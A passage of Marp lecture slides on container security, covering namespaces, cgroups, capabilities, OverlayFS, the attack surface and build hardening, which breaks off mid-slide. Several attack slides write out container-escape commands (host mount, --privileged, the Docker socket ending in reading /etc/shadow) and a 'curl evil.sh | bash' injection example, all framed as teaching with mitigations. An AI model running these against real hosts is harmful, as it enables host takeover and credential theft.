---
marp: true
theme: default
paginate: true
header: 'Container Security :: Harokopio University * Efrei'
footer: 'Anargyros Tsadimas'
style: |
  section {
    font-family: 'Segoe UI', Tahoma, Geneva, Verdana, sans-serif;
  }
  section.title {
    background-color: #E8686D;
    color: white;
    text-align: center;
    display: flex;
    flex-direction: column;
    justify-content: center;
  }
  section.title h1, section.title h2 {
    color: white;
  }

   section.medium {
    font-size: 20px;
  }
  section.small {
    font-size: 18px;
  }

  section.xsmall {
    font-size: 16px;
  }

  section.xxsmall {
    font-size: 14px;
  }
  h1 {
    color: #E8686D;
    margin-top: 0;
    margin-bottom: 0.3em;
  }
  h2 {
    color: #E8686D;
    margin-top: 0;
    margin-bottom: 0.3em;
  }
  code {
    background-color: #f0f0f0;
    padding: 2px 6px;
    border-radius: 3px;
  }
  pre {
    background-color: #e8e8e8;
    color: #333333;
    padding: 16px;
    border-radius: 8px;
  }
  table {
    font-size: 0.7em;
  }
  img {
    margin: 0;
  }
  p:has(img) {
    margin: 0;
  }
  .columns {
    display: flex;
    gap: 1em;
    align-items: flex-start;
  }
  .columns .col {
    flex: 1;
  }
---

<!-- _class: title -->

# Container Security

## From Kernel Foundations to Production

---

<!-- _class: small -->
# Contents

- Virtualization: Containers vs VMs
- Containers Standards
- Container Internals: The Kernel Foundations
  - Linux Capabilities
  - Namespaces
  - Control Groups
  - OverlayFS
- Attack Surface
- Securing the Container Build Process
- Securing the Container Runtime Process
  - Seccomp, AppArmor, SELinux, eBPF
- Container Sandboxing Approaches

---
<!-- _class: small -->

# Virtualization: Resource Sharing

<div class="columns">
<div class="col">

![w:560](./img/cpu-time-slicing.svg)

</div>
<div class="col">

Resource virtualization

Pretend that we have many CPUs

- A single CPU is time-sliced across multiple threads (T1, T2, T3)
- Each thread believes it has its own dedicated processor

</div>
</div>

---

<!-- _class: small -->

# Virtualization: Virtual Machines

<div class="columns">
<div class="col">

![w:560](./img/hypervisor-types.svg)

</div>
<div class="col">

It is the process of creating a virtual representation of something based on software, such as a virtual application, server, storage or network

- Each VM runs its own OS on top of a **Virtualization layer (Hypervisor)**
- All running on a **Physical server**

</div>
</div>

---

# Virtualization: Types



![h:500](./img/vms-vs-containers.svg)

---
# Virtualization: containers inside VMs

![h:480](./img/containers-inside-vms.svg)

In the cloud the two are combined: containers run inside VMs, which isolate customers from each other.


---

# Container Ecosystem

![w:1100](./img/code-to-containers.svg)

---

<!-- _class: medium -->
# Container Standards

**Open Container Initiative** (OCI): a set of standards for containers, describing the image format, runtime, and distribution.
- **Image Spec** -- defines how container images are built and structured
- **Runtime Spec** -- defines how to run a container from an image
- **Distribution Spec** -- defines how images are pushed/pulled from registries, standardizing registry APIs, image signing, and content discovery
- NOT specific to kubernetes.

**Container Runtime Interface** (CRI) in Kubernetes: An API that allows you to use different container runtimes in Kubernetes.
- high-level specs: enables kubelet to talk to any OCI compliant container runtimes.
- specific to Kubernetes.

---

<!-- _class: xsmall -->

# All together
<!-- _class: xsmall -->

<div class="columns">
<div class="col">

![h:400](./img/docker-kubernetes-together.svg)

</div>
<div class="col">

- **CRI** defines how Kubernetes interacts with different container runtimes
- **OCI** provides specifications for container images and running containers
- **runc** is an OCI-compliant tool for spawning and running containers

> **Note:** In a Kubernetes cluster, only **one** high-level runtime (containerd **or** CRI-O) is configured per node -- they are alternatives, not used simultaneously.

</div>
</div>

---
<!-- _class: xsmall -->

# Docker projects

![h:500](./img/docker-stack.svg)



---

<!-- _class: medium -->

# Containerd vs CRI-O

**containerd**

containerd is a high-level container runtime that came from Docker. It implements the CRI spec. It pulls images from registries, manages them and then hands over to a lower-level runtime, which uses the features of the Linux kernel to create processes we call 'containers'.

**CRI-O**

CRI-O is another high-level container runtime which implements the Kubernetes Container Runtime Interface (CRI). It's an alternative to containerd.

Detect which one is used in kubernetes: `kubectl get nodes -o wide`

> **dockershim removed in Kubernetes 1.24+** (2022): Kubernetes can no longer talk to Docker directly. If you still need Docker Engine as a runtime, you must use **cri-dockerd** -- a standalone CRI adapter. Most clusters have migrated to containerd or CRI-O.



---
<!-- _class: small -->


# runc

<div class="columns">
<div class="col">

![w:560](./img/runc-steps.svg)

</div>
<div class="col">

**runc** is an OCI-compatible container runtime. It implements the OCI specification and runs the container processes.

runc is sometimes called the "reference implementation" of OCI.

**runc** provides all of the low-level functionality for containers, interacting with existing low-level Linux features, like **namespaces** and **control groups**. It uses these features to create and run container processes.

runc is a tool for running containers on Linux. On Windows, the equivalent is Microsoft's Host Compute Service (HCS) with **runhcs**.

</div>
</div>

---
<!-- _class: small -->

# Orchestrators

![h:520](./img/container-landscape.svg)

---

# Definitions

- **Container engine** - accepts user requests, pulls images, and from the end user's perspective runs the container

- **Container runtime** - manages the container lifecycle: configuring its environment, running it, stopping it
  - **high level** container runtimes (CRI) - the valves which feed the pistons
  - **low level** container runtimes - the pistons which do the heavy lifting

- **Container orchestrator** - manages sets of containers across different computing resources, handling network and storage configurations

---

# Comparison

| Task | Container Engine (docker, podman) | High-level Runtime (containerd, CRI-O) |
|---|---|---|
| Image Build | YES | NO |
| Image management | YES | YES |
| Container Lifecycle Management | YES | YES |
| Container Orchestration | LIMITED (Swarm, Compose) | NO |
| Networking | YES | NO |
| Volume Management | YES | LIMITED |
| Logging | YES | LIMITED |
| Security and Access Controls | YES | LIMITED |
| cli/API | YES | LIMITED |
| Resource Management | YES | YES |

---
<!-- _class: medium -->

# Alternatives

| Feature | Docker | containerd | LXD | BuildKit | Podman | buildah | runc |
|---|---|---|---|---|---|---|---|
| Performance | High with caching | Efficient, low overhead | High with system containers | Optimized for concurrent ops | Comparable to Docker | Optimized for OCI images | Low-level tool |
| Security | Namespaces, cgroups, SELinux | Namespaces, cgroups | Unprivileged containers | Content-addressable | Rootless, daemonless | Rootless build | Namespaces and cgroups |
| Ease of Use | User-friendly CLI | Lower-level API | Simple REST API | Low-Level Build | Native CLI, similar to Docker | Simple CLI for images | Used indirectly |
| Community Support | Very large, extensive docs | Large, CNCF-backed | Moderate, Canonical-backed | Growing, part of Moby | Growing, Red Hat-backed | Moderate, Red Hat-backed | Small, OCI reference |
| Platform Support | Linux, macOS, Windows | Linux, Windows | Linux only | Linux, Windows | Linux, macOS, Windows | Linux only | Linux only |

---

<!-- _class: xxsmall -->

# Docker Commands Cheatsheet

<div class="columns">
<div class="col">

**Images**
| Command | Description |
|---|---|
| `docker build -t name .` | Build image from Dockerfile |
| `docker images` | List local images |
| `docker pull image:tag` | Pull image from registry |
| `docker rmi image` | Remove an image |
| `docker tag src dst` | Tag an image |
| `docker push image:tag` | Push image to registry |

**Containers**
| Command | Description |
|---|---|
| `docker run -it image sh` | Run interactive container |
| `docker run -d image` | Run in background |
| `docker ps` | List running containers |
| `docker ps -a` | List all containers |
| `docker stop name` | Stop a container |
| `docker rm name` | Remove a container |

</div>
<div class="col">

**Inspect & Debug**
| Command | Description |
|---|---|
| `docker exec -it name sh` | Shell into running container |
| `docker logs name` | View container logs |
| `docker inspect name` | Show container details |
| `docker top name` | Show running processes |
| `docker stats` | Live resource usage |

**Volumes & Networks**
| Command | Description |
|---|---|
| `docker volume create vol` | Create a volume |
| `docker run -v vol:/data` | Mount a volume |
| `docker run -v /host:/ctr` | Bind mount host path |
| `docker network ls` | List networks |
| `docker network create net` | Create a network |

**Compose**
| Command | Description |
|---|---|
| `docker compose up -d` | Start services |
| `docker compose down` | Stop and remove |
| `docker compose logs` | View logs |

</div>
</div>

---

<!-- _class: title -->

# Container Internals: The Kernel Foundations

---



# Linux System Calls


<div class="columns">

<div class="col">

![w:100%](./img/syscalls.svg)

</div>

<div class="col">


Applications run in what's called **user space**, which has a lower level of privilege than the operating system kernel.

If an application wants to do something like access a file, communicate using a network, or even find the time of day, it has to **ask the kernel** to do it on the application's behalf. The programmatic interface that the user space code uses to make these requests of the kernel is known as the **system call** or **syscall** interface.
</div>

</div>

---

<!-- _class: small -->
# Linux System Calls

There are about 380 different system calls on x86-64:

- `read` - read data from a file
- `write` - write data to a file
- `openat` - open a file for subsequent reading or writing (modern libc calls `openat`, not `open`)
- `execve` - run an executable program
- `chown` - change the owner of a file
- `fork` - create a new process

Example:
```bash
strace -f -e trace=all cat /etc/passwd
strace -c cat /etc/passwd
ausyscall --dump  # see all system calls (from the auditd package)
```

---

# Permissions

```
- r w x r w x r w x
|  |       |       |
|  |       |       +-- Read, write, and execute for all other users
|  |       +---------- Read, write, and execute for group owner
|  +------------------ Read, write, and execute for file owner
+--------------------- File type (- = regular, d = directory)
```

Numeric mode example: `754`
- **7** (user): rwx = 4+2+1
- **5** (group): r-x = 4+0+1
- **4** (other): r-- = 4+0+0

---

# Permissions

**Setuid** - "Regardless of who runs this program, run it as the user who owns it, not the user that executes it."
```bash
ls -l /usr/bin/passwd
-rwsr-xr-x 1 root root 68208 /usr/bin/passwd
```

**Setgid** - On a file: it runs with the privileges of the file's **group**, not the group of the user who runs it. On a directory: new files inherit the directory's group.

**Sticky Bits** - When a directory has the sticky bit set, its files can be deleted or renamed only by the file owner, directory owner and the root user.
```bash
drwxrwxrwt 26 root root 1191936 tmp
```

---

# Security implications of setuid

Imagine what would happen if you set setuid on, say, bash. Any user who runs it would be in a shell, running as the root user.

Because setuid provides a dangerous pathway to privilege escalation, some container image scanners will report on the presence of files with the setuid bit set.

You can also prevent it from being used with the `--no-new-privileges` flag on a docker run command.

---

<!-- _class: medium -->
# Linux Capabilities: Overview

![h:300](./img/linux-cap.svg)

- In traditional Linux systems, the root user (UID 0) has all privileges. However, this "all-or-nothing" model can be risky.
- **Linux Capabilities** break down root's powers into distinct units, allowing processes to get only the privileges they actually need -- improving security.
- **Split the root permission into small pieces** that are able to be distributed individually on a thread basis without having to grant all permissions to a specific process at once

---

# Linux Capabilities - how to?

There are two ways a process can obtain a set of capabilities:

- **Inherited capabilities**: A process can inherit a subset of the parent's capability set. To inspect: `/proc/<PID>/status`

- **File capabilities**: It's possible to assign capabilities to a binary, e.g. using `setcap`. The process created when executing a binary of this type is then allowed to use the specified capabilities on runtime.

---

# Linux Capabilities: Decoding

```bash
$ ps
    PID TTY          TIME CMD
 142586 pts/1    00:00:01 zsh

$ cat /proc/142586/status | grep Cap
CapInh: 0000000800000000
CapPrm: 0000000000000000
CapEff: 0000000000000000
CapBnd: 000001ffffffffff
CapAmb: 0000000000000000

$ capsh --decode=000001ffffffffff
0x000001ffffffffff=cap_chown,cap_dac_override,...

$ getpcaps 142586
142586: cap_wake_alarm=i
```

---

# Linux Capabilities: Capability Sets

- **CapInh** -- Inherited - Which capabilities can be passed from parent to child processes during exec()
- **CapPrm** -- Permitted - What the process is allowed to make effective or pass to child processes
- **CapEff** -- Effective - What the process is currently allowed to do
- **CapBnd** -- Bounding - Hard limit for the process and its children. You can't ever get a capability if it's not in this set
- **CapAmb** -- Ambient - A newer mechanism to preserve capabilities across exec() without needing special binaries

---

# Linux Capabilities examples

- `CAP_NET_BIND_SERVICE` - Bind to ports < 1024 (e.g., port 80)
- `CAP_SYS_ADMIN` - Powerful & broad: mount filesystems, set hostname, etc. Often called "the new root"
- `CAP_NET_ADMIN` - Modify network interfaces, routing tables
- `CAP_SYS_TIME` - Change system clock
- `CAP_CHOWN` - Change file ownership
- `CAP_DAC_OVERRIDE` - Bypass file permission checks
- `CAP_SETUID` / `CAP_SETGID` - Change user/group IDs

To see all: `man 7 capabilities`

---

# Replacing setuid with capabilities

Assigning the setuid bit to binaries is a common way to give programs root permissions. Linux capabilities is a great alternative to reduce the usage of setuid.

Example:
```bash
$ ls -l $(which passwd)
-rwsr-xr-x 1 root root 80856 /usr/bin/passwd
```

Instead of giving full root via setuid, grant only the specific capability needed.

---


# Linux Capabilities in containers

By default, containers may run as root but with reduced capabilities, making them safer than full root access.

Example:
```bash
docker run --cap-drop ALL --cap-add NET_BIND_SERVICE myapp
```

This drops all privileges, then only adds the ability to bind to low ports.

> **Common misconception:** Dropping all capabilities does **not** prevent a process from reading/writing files. Standard Linux file permissions (UID/GID) still apply independently. A root process with zero capabilities can still read `/etc/shadow` if file permissions allow it. Capabilities control *kernel-level operations* (binding low ports, loading modules), not basic file I/O.

---

# Linux Capabilities: capsh Demo

The `capsh` command can run a particular process and restrict the set of available capabilities.

```bash
$ sudo -s                       # capsh needs root to drop capabilities
# touch /tmp/f
# chown nobody /tmp/f           # works: root has CAP_CHOWN

# capsh --drop=cap_chown -- -c "chown root /tmp/f"
chown: changing ownership of '/tmp/f': Operation not permitted
```

Without `CAP_CHOWN`, even root cannot change the owner of a file.

> `ping` is no longer a good example: modern distributions let ordinary users send ICMP echo through ICMP sockets (`net.ipv4.ping_group_range`), so ping works without `CAP_NET_RAW`.

---

# Linux Capabilities commands

| Command | Description |
|---|---|
| **capsh** | capability shell wrapper to test Linux capabilities |
| **captest** | performs a set of tests related to capabilities |
| **filecap** | shows available capabilities set on binaries in $PATH |
| **firejail** | sandboxes applications |
| **getcap** | queries the available file capabilities |
| **getpcaps** | shows the available process capabilities |
| **netcap** | shows network-related processes and their capabilities |
| **pscap** | shows overview of processes and their assigned capabilities |
| **setcap** | adds or removes available file capabilities |

---

<!-- _class: title -->

# Container Basics
---

# Containers are based on

![h:260](./img/process-namespaces-cgroups.svg)

**Namespaces** - Isolate what a process sees - Separate hostname, PID space, network


**Cgroups** - Limit what a process can use - Limit CPU, memory, I/O


---

# Namespaces

Namespaces are a Linux kernel feature added step by step: the mount namespace in 2002 (kernel 2.4.19), PID and network namespaces in 2008 (2.6.24), user namespaces in 2013 (3.8), the cgroup namespace in 2016 and the time namespace in 2020. They provide **processes** with **their own system view**, thus **isolating** independent processes from each other. In other words, namespaces **define the set of resources that a process can use** (You cannot interact with something that you cannot see).

At a high level, they allow fine-grain partitioning of global operating system resources such as mounting points, network stack and inter-process communication utilities. They are represented as files under the `/proc/<pid>/ns` directory.

---

# Namespaces

- **user** namespace - its own set of user IDs and group IDs. Root inside != root outside
- **process ID** (PID) namespace - independent set of PIDs. First process is PID 1
- **network** namespace - independent network stack: routing table, IP addresses, sockets, firewall
- **mount** namespace - independent list of mount points
- **IPC** namespace - its own IPC resources (System V IPC and POSIX message queues)
- **UTS** namespace - different host and domain names
- **cgroup** namespace - its own view of the cgroup tree
- **time** namespace - its own boot and monotonic clocks

```bash
unshare --user --pid --map-root-user --mount-proc --fork bash
```

---

<!-- _class: medium -->

# User namespace

- Isolates security-related identifiers and attributes: user IDs, group IDs, the root directory, keys, and capabilities
- A process's user and group IDs can be **different inside and outside** a user namespace
- A process can have a normal unprivileged user ID outside a user namespace while having **user ID 0 inside** the namespace

```bash
$ id
uid=1000(rg) gid=1000(rg) groups=1000(rg),963(docker),998(wheel)

$ unshare -U /bin/bash
[nobody@host ~]$ id
uid=65534(nobody) gid=65534(nobody) groups=65534(nobody)
```

If a user ID has no mapping inside the namespace, system calls return the value defined in `/proc/sys/kernel/overflowuid`, which defaults to `65534`. Initially, a user namespace has no user ID mapping, so all user IDs inside the namespace map to this value.

---

# User namespace

![h:500](./img/user-ns.svg)

---

<!-- _class: small -->

# Process namespaces

<div class="columns">
<div class="col">

![w:560](./img/pid-namespace.svg)

</div>

<div class="col">


- Isolates process IDs
- Processes in one namespace can't see or affect processes in another. Each container can have its own process tree, starting from PID 1.

**PID namespace isolation**: processes in the child namespace have no way of knowing of the parent process's existence. However, processes in the parent namespace have a complete view of processes in the child namespace.

</div>
</div>

---

<!-- _class: small -->
# Network namespaces


<div class="columns">
<div class="col">

![w:520](./img/bridge-networking.svg)

</div>

<div class="col">


- Isolates network resources like interfaces, IP addresses, ports, and routing tables
- Containers can have separate network stacks

A network namespace allows each process to see an entirely different set of networking interfaces. Even the loopback interface is different for each network namespace.

```bash
ip a
sudo unshare --net /bin/bash
ip a
```

</div>
</div>

---

<!-- _class: small -->

# mount namespace

<div class="columns">
<div class="col">

![w:560](./img/mount-namespace.svg)

</div>

<div class="col">


- Isolates filesystem mount points
- Each container can have its own view of the filesystem

Linux maintains a data structure for all the mountpoints of the system. With namespaces, this data structure can be cloned so that processes under different namespaces can change the mountpoints without affecting each other.

```bash
sudo unshare --mount /bin/bash
mount -t tmpfs tmpfs /mnt
findmnt /mnt   # visible here
# in another terminal on the host:
findmnt /mnt   # nothing: the mount exists
               # only in the new namespace
```

</div>
</div>  

---

<!-- _class: small -->

# IPC namespace


![h:380](./img/ipc-namespace.svg)

 
- Isolates inter-process communication resources (shared memory, semaphores, message queues)
- Processes in one IPC namespace cannot see or interact with IPC objects in another

The IPC namespace provides isolation for process communication mechanisms such as semaphores, message queues, shared memory segments, etc. Normally when a process is forked it inherits all the IPC’s which were opened by its parent. The processes inside an IPC namespace can't see or interact with the IPC resources of the upper namespace.




---

# Useful namespaces commands

- **unshare** - run a program in a new namespace, isolating it from the parent process
- **lsns** - lists the current namespaces on the system
- **ip netns** - is part of the iproute2 suite and is used to manage network namespaces
- **nsenter** - enter an existing namespace of another process

---

<!-- _class: medium -->

# cgroups

<div class="columns">
<div class="col">

![w:560](./img/cgroup-tree.svg)

</div>

<div class="col">

A control group (cgroup) is a Linux kernel feature that limits, accounts for, and isolates the resource usage (CPU, memory, disk I/O, number of processes) of a collection of processes.

Cgroups provide:

- **Resource limits** -- limit how much of a resource a process can use
- **Prioritization** -- control resource usage compared to other cgroups
- **Accounting** -- resource limits are monitored and reported
- **Control** -- freeze or kill all processes in a cgroup at once

</div>
</div>

---

# cgroups

Check version:
```bash
mount -l | grep cgroup
```

Create a new cgroup:
```bash
sudo mkdir /sys/fs/cgroup/my_cgroup
ls /sys/fs/cgroup/my_cgroup
echo "100M" | sudo tee /sys/fs/cgroup/my_cgroup/memory.max
```

---

<!-- _class: small -->

# cgroups v1 vs v2

Most modern distributions now use **cgroups v2** (unified hierarchy). Key differences:

| | cgroups v1 | cgroups v2 |
|---|---|---|
| **Hierarchy** | Multiple hierarchies (one per controller) | Single unified hierarchy |
| **Resource control** | Controllers mounted separately | All controllers in one tree |
| **Delegation** | Complex, error-prone | Safe delegation to unprivileged users |
| **Pressure info** | Not available | PSI (Pressure Stall Information) support |
| **Rootless containers** | Limited support | Full support |

```bash
# Check which version is active:
stat -fc %T /sys/fs/cgroup/
# cgroup2fs = v2, tmpfs = v1
```

> cgroups v2 is the default in Ubuntu 21.10+, Fedora 31+ and Debian 11+ (a choice of the distribution and systemd, not of the kernel). Rootless containers need it to set resource limits. cgroups v1 is legacy: systemd 258 (2025) removed support for it.

---

<!-- _class: small -->

# OverlayFS and Docker's Storage Driver

Docker stores image layers with the Linux kernel's **OverlayFS**: the classic **overlay2** storage driver, or, on new installations since Docker 29, the **overlayfs snapshotter** of the containerd image store. OverlayFS is — a **union filesystem** that merges multiple directory layers into a single unified view.

**How it works:**

```
┌─────────────────────────────┐  ← What the container sees
│       Merged (union view)   │     (reads from upper first,
│                             │      falls back to lower)
├─────────────────────────────┤
│   Upper (container layer)   │  ← Read-write: new/modified files go here
├─────────────────────────────┤
│   Lower (image layers)      │  ← Read-only: base image + each Dockerfile step
│   ┌───────────────────────┐ │
│   │ Layer 3: COPY app.py  │ │
│   │ Layer 2: RUN apt ...  │ │
│   │ Layer 1: FROM ubuntu  │ │
│   └───────────────────────┘ │
└─────────────────────────────┘
```

- **Lower layers** are read-only and shared across containers using the same image
- **Upper layer** is per-container — writes use **copy-on-write** (CoW): the file is copied up from a lower layer, then modified
- **Deleting** a file creates a **whiteout** marker in the upper layer to hide the lower file

---

<!-- _class: small -->

# OverlayFS: Why It Matters

```bash
# Check Docker's storage driver
# (overlay2, or overlayfs with the containerd image store)
docker info | grep -A1 "Storage Driver"

# See the layers of an image
docker inspect ubuntu --format '{{json .RootFS.Layers}}' | python3 -m json.tool

# See overlay mounts of a running container (from inside)
docker exec <container> cat /proc/1/mountinfo | grep overlay
```

**Security implications:**

| Concern | Details |
|---|---|
| **Layer leaking** | Secrets added in early layers persist even if deleted later — each layer is stored independently |
| **Shared layers** | All containers from the same image share lower layers — efficient but a compromised image affects all |
| **Copy-on-write overhead** | First write to a large file copies the entire file to the upper layer |
| **Whiteout files** | Deleted files are hidden, not truly removed — forensic tools can still find them in lower layers |

> Every `RUN`, `COPY`, and `ADD` instruction in a Dockerfile creates a new layer. Minimize layers and never put secrets in any layer.

---

# Linux Containers

<div class="columns">
<div class="col">

![w:560](./img/distros-one-kernel.svg)

</div>

<div class="col">

What is different in each Linux distribution?
</div>
</div>

---

<!-- _class: small -->
# Linux vs Windows


![h:480](./img/docker-linux-windows.svg)



> runhcs is a fork of runc

---

<!-- _class: medium -->

# Linux containers on Windows

Since containers share a kernel with the host, running Linux containers directly on Windows isn't possible -- virtualization is required.

**Hyper-V backend** (Docker Desktop < 2.3, 2020):
- Used a **Moby VM** (LinuxKit-based Hyper-V VM) as a Linux Container Host
- Docker Client on Windows communicated with Docker Daemon inside the Moby VM

**WSL 2 backend** (Docker Desktop 2.3+, default since 2020):
- Uses a lightweight **WSL 2 utility VM** instead of a full Hyper-V VM
- Better performance, faster startup, lower memory usage
- Docker Engine runs directly inside the WSL 2 distribution

---

# Security Challenges in Containers vs. VMs

| | Containers | VMs |
|---|---|---|
| **Isolation** | Weaker. Shared host kernel | Stronger. Own OS and kernel |
| **Attack Surface** | Larger. Runtime, images, registries, orchestrators | Smaller. Hypervisor and guest OS |
| **Kernel Sharing** | All share host kernel | Separate kernels |
| **Image Security** | Relies on trusted base images | Less exposure to untrusted images |
| **Configuration** | Complex, prone to misconfig | More straightforward |
| **Resource Isolation** | cgroups, but no limits unless you set them | Fixed resources per VM |
| **Runtime Security** | Difficult to monitor ephemeral workloads | Easier to monitor |

---

<!-- _class: title -->

# Attack Surface

---
<!-- _class: xxsmall -->

# Attack surface

![h:560](./img/surface.svg)

---

<!-- _class: medium -->

# Attack Surface Overview

Containers introduce multiple layers where security can fail:

| Attack Layer | Examples | Risk Level |
|---|---|---|
| **Network** | Exposed ports, missing network policies, unencrypted traffic | High |
| **Host** | Misconfigured Docker daemon, unpatched kernel, weak file perms | Critical |
| **Container Runtime** | `--privileged`, excessive capabilities, Docker socket mount | Critical |
| **Images** | Vulnerable base images, embedded secrets, unverified registries | High |
| **Orchestration** | Open Kubernetes API, permissive RBAC, no network policies | High |
| **Supply Chain** | Compromised CI/CD, tampered base images, dependency confusion | Medium-High |
| **Application** | RCE vulnerabilities, SSRF, code injection | High |

A single misconfiguration at **any** layer can cascade into full host compromise. Defense in depth means hardening **every** layer.

---

# Attack via Network

**Attack Vector:** Malicious Network Traffic -- Containers may be exposed to untrusted networks unintentionally.

**Example:**
- A containerized app runs with `-p 80:80` and is unintentionally exposed to the internet. If the app has a known RCE vulnerability, an attacker can directly access it.
- Scanning for open ports and exploiting misconfigurations to gain access to worker nodes.

**Mitigation:**
Use network policies, only expose needed ports, use firewalls and reverse proxies.

---

# Attack via Host Configuration

**Attack Vector:** Misconfigured Host System

**Examples:**
- Discovering insecure file permissions to access sensitive files, such as container configuration files.
- Running a container with `--privileged` grants it almost full access to the host.

**Mitigation:**
Never use `--privileged` unless absolutely necessary. Use seccomp, AppArmor, and drop capabilities.

---

# Attack via Host Vulnerabilities

**Attack Vector:** Unpatched Host Vulnerabilities

**Example:**
- Identifying and exploiting unpatched kernel vulnerabilities to gain root privileges on worker nodes.
- An unpatched kernel vulnerability (like Dirty COW) can be exploited from a container to escalate privileges to host root.

**Mitigation:**
Keep the host OS and kernel up to date. Use security modules like SELinux/AppArmor.

---

<!-- _class: medium -->

# Attack via Host Application Vulnerabilities

**Attack Vector:** Unpatched Host Application Vulnerabilities

**Examples:**
- **CVE-2019-5736** (runc): A malicious container could overwrite the host `runc` binary during `docker exec`, gaining root on the host
- **CVE-2024-21626** (Leaky Vessels): runc process leak allowed container escape via `/proc/self/fd/` to access host filesystem
- Outdated Docker daemon versions with known privilege escalation bugs

**Mitigation:**
- Keep Docker Engine, containerd, and runc updated
- Subscribe to security advisories (Docker, NIST NVD)
- Use container-optimized OS distributions (Bottlerocket, Flatcar) that auto-update

---

<!-- _class: medium -->

# Attack via Container Orchestration Vulnerabilities

**Attack Vector:** Misconfigured Container Orchestration

**Examples:**
- Kubernetes API server exposed without authentication → attacker creates privileged pods
- Overly permissive RBAC: `cluster-admin` role bound to default service accounts
- Etcd (K8s datastore) exposed without TLS → secrets readable in plaintext
- Missing `NetworkPolicy` → any pod can talk to any other pod

```bash
# Check for anonymous access to K8s API
curl -k https://<k8s-api>:6443/api/v1/pods
```

**Mitigation:**
- Enable RBAC with least-privilege roles. Never grant `cluster-admin` by default
- Use NetworkPolicies to restrict pod-to-pod traffic
- Enable audit logging and mutual TLS on all components

---

<!-- _class: medium -->

# Attack via Compromised Container Images

**Attack Vector:** Supply Chain Compromise

**Examples:**
- Pulling `FROM` an unverified public image that contains a cryptominer or backdoor
- Typosquatting: `pythonn:3.11` (extra n) instead of `python:3.11`
- CI/CD pipeline compromised → attacker injects `RUN curl evil.sh | bash` into Dockerfiles
- Base image updated upstream with a vulnerability → all downstream images affected

**Mitigation:**
- Verify image signatures with **Cosign** (Sigstore); Docker Content Trust (Notary v1) has been retired
- Pin images by **digest** not just tag: `python@sha256:abc123...`
- Scan images in CI/CD with Trivy/Grype **before** deployment
- Use private registries with access control and vulnerability scanning

---

<!-- _class: small -->

# Attack via Container Vulnerabilities and Misconfigs

**Attack Vector:** Exploiting Vulnerable or Misconfigured Containers

**Examples:**
- Running as root inside the container → easier to exploit kernel vulnerabilities
- Using an old base image with known CVEs (e.g., `debian:stretch` with hundreds of CVEs)
- Hardcoded credentials in environment variables or baked into image layers
- Writable root filesystem → attacker can modify binaries, install tools

```bash
# Check if container runs as root
docker exec <container> id
# uid=0(root) gid=0(root)  ← BAD
```

**Mitigation:**
- Always use `USER nonroot` in Dockerfiles
- Use `--read-only` filesystem with `tmpfs` for temp directories
- Scan images regularly and rebuild with updated base images
- Never hardcode secrets — use Docker secrets or external vaults

---

<!-- _class: small -->

# Attack via Container Escape

**Attack Vector:** Attacker Gains Privileged Access to Container

**Description:** Breaking out of the container's isolation and gaining access to the host system.

**Example:**
- Exploiting vulnerabilities in the container runtime or abusing host system misconfigurations
- A host directory mounted into the container: no special capability is needed
- `--privileged` (or `CAP_SYS_ADMIN` without seccomp/AppArmor): mount the host's disk

```bash
# a host mount is enough
docker run --rm -it -v /:/mnt alpine chroot /mnt
# privileged: mount the host disk (find its name with lsblk)
docker run --rm -it --privileged alpine \
  sh -c 'mount /dev/sda1 /mnt && chroot /mnt'
```

**Mitigation:**
Use runtime security (gVisor, Kata Containers), drop unnecessary capabilities, use seccomp and AppArmor.

---

<!-- _class: small -->

# Attack via Docker Socket

**Attack Vector:** Mounting `/var/run/docker.sock` into a container

The Docker socket is the API endpoint for the Docker daemon. Mounting it into a container gives **full control of Docker on the host** -- equivalent to root access.

```bash
# Mount the socket into a container
docker run -v /var/run/docker.sock:/var/run/docker.sock -it docker sh

# From inside: start a new container that mounts the host root
docker run -v /:/host -it alpine chroot /host

# You now have a root shell on the host
cat /etc/shadow
```

**Why it matters:** CI/CD tools, monitoring agents, and deployment tools often request socket access. Granting it = granting root.

**Mitigation:** Avoid socket mounts. `:ro` does **not** help: it applies to the socket file, not to the API calls made through it. If a tool needs the API, put a socket proxy in front that allows only the calls it needs (e.g. read-only `GET`s), or use rootless Docker or Sysbox.

---

<!-- _class: small -->

# Lab: Attacker's Mindset with whoami-container

**whoami-container** is a small script that reads `/proc/self` and prints what the container may do -- see the world through an attacker's eyes. No special tool needed: the kernel answers everything.

```bash
docker build -t whoami-container .     # script + Dockerfile: see Lab.md

# Default container -- see what's exposed
docker run --rm whoami-container

# Privileged container -- everything is open
docker run --rm --privileged whoami-container

# Hardened container -- minimal attack surface
docker run --rm --cap-drop=ALL --cap-add=NET_BIND_SERVICE \
  --security-opt=no-new-privileges --read-only --user 1000:1000 \
  whoami-container
```

Compare: user, capabilities (14 / 41 / 1), seccomp, no_new_privs, AppArmor, user namespace map, read-only root fs.

---

<!-- _class: small -->
# Container security spans the full lifecycle

![h:420](./img/lifecycle.svg)

Every phase has its own risks, so every phase needs its own defences: no single tool covers the whole lifecycle.

---

<!-- _class: title -->

# Securing the Container Build Process

---

<!-- _class: small -->
# Rules

- Use Minimal Base Images
- Pin Image Versions
- Run as Non-Root User
- Use Multi-Stage Builds
- Scan Images for Vulnerabilities
- Use .dockerignore File
- Avoid Hardcoding Secrets
- Set Permissions on Files
- Digitally Sign Images
- Enable read-only filesystem
- Least privilege

---

# Use Minimal Base Images

Reduces attack surface and image size.

Instead of:
```dockerfile
FROM ubuntu:latest
```

Use:
```dockerfile
FROM python:3.14-alpine
```

---

<!-- _class: small -->

# The `scratch` Image

`scratch` is a special empty image — it has **no filesystem, no shell, no libraries, nothing**. It doesn't even count as a layer.

To run anything on `scratch`, your binary must be **statically compiled** — all libraries linked into the executable itself, since there is no libc or any shared library in the image.

```c
// hello.c
#include <stdio.h>
int main() { printf("Hello from scratch!\n"); return 0; }
```

```bash
gcc -o hello -static hello.c
```

```dockerfile
FROM scratch
ADD hello /
CMD ["/hello"]
```

**Why `-static`?** Normally, `gcc` produces a **dynamically linked** binary that depends on shared libraries (`libc.so`, `ld-linux.so`, etc.) at runtime. Without `-static`, the binary will fail with `no such file or directory` because `scratch` has none of these libraries. Static compilation embeds everything into a single self-contained binary.

> `scratch` produces the **smallest possible images** — ideal for Go, Rust, or C programs.

---

# Pin Image Versions

Avoids pulling updated images with unknown changes or vulnerabilities.

Use:
```dockerfile
FROM node:24.24.0-alpine
```

Instead of:
```dockerfile
FROM node
```

Latest image can have vulnerabilities. Avoid Using `latest` Tag -- it can lead to inconsistent or insecure builds.

---

<!-- _class: medium -->

# Run as Non-Root User

Limits the damage if the container is compromised.

Bad:
```dockerfile
FROM node:24-alpine
WORKDIR /app
